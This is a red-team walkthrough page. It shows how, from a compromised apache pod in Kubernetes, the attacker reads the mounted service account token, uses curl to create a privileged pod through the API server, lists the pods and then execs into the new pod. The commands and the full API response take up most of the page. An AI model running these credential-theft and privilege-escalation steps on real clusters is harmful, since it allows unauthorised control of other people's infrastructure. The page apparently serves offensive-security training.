---
title: "Kubernetes: Deploying a Privileged Pod"
weight: 5
summary: "With namespace-admin rights, create a privileged pod straight through the API with curl, confirm it's running, and exec into it."
format: "Red walkthrough"
---

## Initial privileged pod creation

From the compromised apache pod, grab the service account token and post a pod spec with `privileged: true`:

```text
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -X POST https://kubernetes.default.svc/api/v1/namespaces/default/pods \
  -s --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt \
  -H "Authorization: Bearer $TOKEN" \
  -H "Content-Type: application/json" \
  -d '{
      "apiVersion": "v1",
      "kind": "Pod",
      "metadata": {
        "name": "apache-real-privileged-pod",
        "namespace": "default",
        "labels": {
          "app": "apache"
        }
      },
      "spec": {
        "containers": [
          {
            "name": "httpd",
            "image": "httpd:2.4",
            "securityContext": {
              "privileged": true
            },
            "ports": [
              {
                "containerPort": 80,
                "protocol": "TCP"
              }
            ]
          }
        ]
      }
  }'
```

The API server accepts it and returns the new pod object:

```json
{
  "kind": "Pod",
  "apiVersion": "v1",
  "metadata": {
    "name": "apache-real-privileged-pod",
    "namespace": "default",
    "uid": "9c882e48-f264-4a6c-b828-2b3e4771a8cf",
    "resourceVersion": "56300",
    "creationTimestamp": "2026-11-28T07:33:20Z",
    "labels": {
      "app": "apache"
    },
    "managedFields": [
      {
        "manager": "curl",
        "operation": "Update",
        "apiVersion": "v1",
        "time": "2026-11-28T07:33:20Z",
        "fieldsType": "FieldsV1",
        "fieldsV1": {
          "f:metadata": {
            "f:labels": {
              ".": {},
              "f:app": {}
            }
          },
          "f:spec": {
            "f:containers": {
              "k:{\"name\":\"httpd\"}": {
                ".": {},
                "f:image": {},
                "f:imagePullPolicy": {},
                "f:name": {},
                "f:ports": {
                  ".": {},
                  "k:{\"containerPort\":80,\"protocol\":\"TCP\"}": {
                    ".": {},
                    "f:containerPort": {},
                    "f:protocol": {}
                  }
                },
                "f:resources": {},
                "f:securityContext": {
                  ".": {},
                  "f:privileged": {}
                },
                "f:terminationMessagePath": {},
                "f:terminationMessagePolicy": {}
              }
            },
            "f:dnsPolicy": {},
            "f:enableServiceLinks": {},
            "f:restartPolicy": {},
            "f:schedulerName": {},
            "f:securityContext": {},
            "f:terminationGracePeriodSeconds": {}
          }
        }
      }
    ]
  },
  "spec": {
    "volumes": [
      {
        "name": "kube-api-access-frxw8",
        "projected": {
          "sources": [
            {
              "serviceAccountToken": {
                "expirationSeconds": 3607,
                "path": "token"
              }
            },
            {
              "configMap": {
                "name": "kube-root-ca.crt",
                "items": [
                  {
                    "key": "ca.crt",
                    "path": "ca.crt"
                  }
                ]
              }
            },
            {
              "downwardAPI": {
                "items": [
                  {
                    "path": "namespace",
                    "fieldRef": {
                      "apiVersion": "v1",
                      "fieldPath": "metadata.namespace"
                    }
                  }
                ]
              }
            }
          ],
          "defaultMode": 420
        }
      }
    ],
    "containers": [
      {
        "name": "httpd",
        "image": "httpd:2.4",
        "ports": [
          {
            "containerPort": 80,
            "protocol": "TCP"
          }
        ],
        "resources": {},
        "volumeMounts": [
          {
            "name": "kube-api-access-frxw8",
            "readOnly": true,
            "mountPath": "/var/run/secrets/kubernetes.io/serviceaccount"
          }
        ],
        "terminationMessagePath": "/dev/termination-log",
        "terminationMessagePolicy": "File",
        "imagePullPolicy": "IfNotPresent",
        "securityContext": {
          "privileged": true
        }
      }
    ],
    "restartPolicy": "Always",
    "terminationGracePeriodSeconds": 30,
    "dnsPolicy": "ClusterFirst",
    "serviceAccountName": "default",
    "serviceAccount": "default",
    "securityContext": {},
    "schedulerName": "default-scheduler",
    "tolerations": [
      {
        "key": "node.kubernetes.io/not-ready",
        "operator": "Exists",
        "effect": "NoExecute",
        "tolerationSeconds": 300
      },
      {
        "key": "node.kubernetes.io/unreachable",
        "operator": "Exists",
        "effect": "NoExecute",
        "tolerationSeconds": 300
      }
    ],
    "priority": 0,
    "enableServiceLinks": true,
    "preemptionPolicy": "PreemptLowerPriority"
  },
  "status": {
    "phase": "Pending",
    "qosClass": "BestEffort"
  }
}
```

## Validate the pod

```text
curl --cacert /var/run/secrets/kubernetes.io/serviceaccount/ca.crt -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/default/pods
```

![screenshot](images/image1.png)

![screenshot](images/image3.png)

## Exec to pod

```text
root@apache-79f59487cb-ppqhn:~/kubectl# ./kubectl exec -it apache-real-privileged-pod -- /bin/sh
```

![screenshot](images/image2.png)
